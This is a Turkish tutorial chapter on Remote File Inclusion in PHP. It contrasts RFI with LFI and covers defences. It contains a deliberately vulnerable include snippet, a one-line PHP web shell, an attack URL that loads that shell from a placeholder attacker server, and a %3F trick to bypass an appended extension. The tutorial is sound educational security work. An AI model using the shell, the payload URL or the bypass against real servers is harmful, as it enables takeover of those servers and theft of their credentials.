---
title: "Bölüm 4 - Remote File Inclusion (RFI)"
ana-not: "[[00_File_Inclusion_İndeks]]"
tarih: 2026-12-26
aliases:
  - RFI Saldırıları
  - LFI ve RFI Farkları
tags:
  - siber-guvenlik
  - web
  - file-inclusion
  - rfi
---

# Bölüm 4 - Remote File Inclusion (RFI)

> 📚 [İndeks](00_File_Inclusion_%C4%B0ndeks.md) · ⬅️ [Bölüm 3](03_LFI_Bypass_Y%C3%B6ntemleri.md)

> [!WARNING]
> **Yasal uyarı**
> Payload'ları yalnızca kendi lab ortamında veya izinli hedeflerde dene.

Remote File Inclusion (RFI), uzak sunucudan dosya dahil etme zafiyeti, saldırganların uzaktaki bir sunucudan dosya dahil ederek zararlı kod çalıştırmasına olanak tanıyan ciddi bir güvenlik açığıdır.

## RFI Nedir?
RFI zafiyeti, web uygulamalarının kullanıcı girdilerini dosya dahil etme işlevlerinde kontrolsüz bir şekilde kullanması sonucu ortaya çıkar. Bu zafiyet, saldırganların uzaktaki bir sunucudan dosya dahil ederek hedef sunucuda zararlı kod çalıştırmasına olanak tanır. Bu tür saldırılar, genellikle PHP gibi dinamik içerik oluşturan sunucu taraflı programlama dillerinde görülür.

## RFI Saldırısı Nasıl Çalışır?
RFI saldırılarının temel mantığı, web uygulamasının kullanıcıdan aldığı bir girdiyi dosya yolu olarak kullanması ve bu girdinin uzaktaki bir sunucudan dosya dahil etmesine izin vermesidir. Örneğin:

```php
<?php
    $file = $_GET['page'];
    include($file);
?>
```

Bu kod, `page` parametresinde belirtilen dosyayı dahil eder. Eğer kullanıcı `https://example.com/index.php?page=https://<attacker-server>/shell.txt` gibi bir değer gönderirse, uygulama `shell.txt` dosyasını uzaktaki sunucudan dahil eder ve çalıştırır.

## LFI ve RFI Arasındaki Farklar

### 1. Dosya Konumu
* **LFI:** Yerel dosyaları dahil eder. Saldırgan, hedef sunucu üzerindeki dosyalara erişim sağlar.
* **RFI:** Uzaktaki dosyaları dahil eder. Saldırgan, uzaktaki bir sunucudan dosya dahil ederek zararlı kod çalıştırır.

### 2. Saldırı Yöntemi
* **LFI:** Saldırgan, hedef sunucudaki dosya yollarını manipüle eder. Genellikle sunucu yapılandırma dosyaları, parola dosyaları veya diğer hassas bilgileri hedef alır.
* **RFI:** Saldırgan, uzaktaki bir sunucudan dosya dahil eder. Genellikle zararlı kodları çalıştırmak ve hedef sunucunun kontrolünü ele geçirmek için kullanılır.

### 3. Gereksinimler
* **LFI:** Yalnızca yerel dosyalara erişim sağlamak için sunucunun iç dosya yollarını bilmek yeterlidir.
* **RFI:** `allow_url_include` ve `allow_url_fopen` gibi PHP yapılandırma ayarlarının etkin olması gerekir. `allow_url_include` PHP 5.2'den beri varsayılan olarak kapalıdır.

### 4. Korunma Yöntemleri
* **LFI:** Kullanıcı girdilerini sıkı bir şekilde doğrulamak ve filtrelemek, dosya yollarını sabitlemek, izinleri doğru ayarlamak.
* **RFI:** `allow_url_include` ve `allow_url_fopen` ayarlarını devre dışı bırakmak, kullanıcı girdilerini sıkı bir şekilde doğrulamak ve filtrelemek.

## RFI Saldırıları ve Senaryoları

### Temel RFI Saldırısı
Saldırganlar, uzaktaki bir sunucuda zararlı bir dosya oluşturur ve bu dosyayı hedef sunucuya dahil etmeye çalışır. Örneğin, saldırgan `https://<attacker-server>/shell.txt` adresinde bir web kabuğu barındırır. Uzantı bilinçli olarak `.txt` seçilir: dosya `.php` olsaydı saldırganın sunucusu kodu kendisi çalıştırır, hedef sunucuya kod yerine yalnızca çıktısı giderdi.

**`shell.txt`**

```php
<?php system($_GET['cmd']); ?>
```

Ardından saldırgan hedef sunucuya şu URL ile istek gönderir.

```
https://example.com/index.php?page=https://<attacker-server>/shell.txt&cmd=id
```

Bu istek, `shell.txt` dosyasını uzaktaki sunucudan dahil eder; `cmd` parametresindeki komut (burada `id`) hedef sunucuda çalışır.

### Zararlı Kod Enjeksiyonu
Saldırganlar, uzaktaki sunucudan zararlı kodları dahil ederek hedef sunucuda bu kodları çalıştırabilir. Bu yöntem, hedef sunucunun kontrolünü ele geçirmek için kullanılır. Örneğin, bir PHP web kabuğu dahil edilerek saldırganın komut çalıştırmasına olanak tanır.

### Kimlik Bilgilerini Çalma
RFI ile dahil edilen web kabuğu üzerinden hedef sunucudaki hassas dosyalar okunabilir ve kimlik bilgileri ele geçirilebilir. Örneğin, `config.php` gibi yapılandırma dosyalarındaki veritabanı kullanıcı adı ve parolası çalınabilir. LFI zafiyetinde ise aynı dosyalar `php://filter` ile okunur.

> [!TIP]
> **Ek not (kaynak metne ait değil)**
> - **Lab'da dosyayı sunmak:** `shell.txt` dosyasının bulunduğu klasörde `python3 -m http.server 8000` çalıştırılır. Adres `http://KENDI_IP:8000/shell.txt` olur.
> - **RFI kapalıysa nasıl anlaşılır:** Hata mesajları açıksa `http:// wrapper is disabled in the server configuration by allow_url_include=0` uyarısı görülür. Bu durumda [LFI yöntemlerine](02_Local_File_Inclusion_LFI.md) dönülür.
> - **Uygulama sona `.php` ekliyorsa:** İstek `shell.txt.php` dosyasına gider ve 404 alınır. Adresin sonuna `%3F` (`?`) konursa eklenen `.php` sorgu kısmına kayar ve `shell.txt` yine yüklenir.
> - **Savunma tarafı:** PHP ayarını kapalı tutmak RFI'yi engeller ama LFI'yi engellemez. İkisi için de [Bölüm 1](01_File_Inclusion_Giri%C5%9F.md)'deki beyaz liste kullanılmalıdır.

---
> 📚 [İndeks](00_File_Inclusion_%C4%B0ndeks.md) · ⬅️ [Bölüm 3](03_LFI_Bypass_Y%C3%B6ntemleri.md) · ➡️ [Bölüm 5](05_LFI_Uygulama.md)
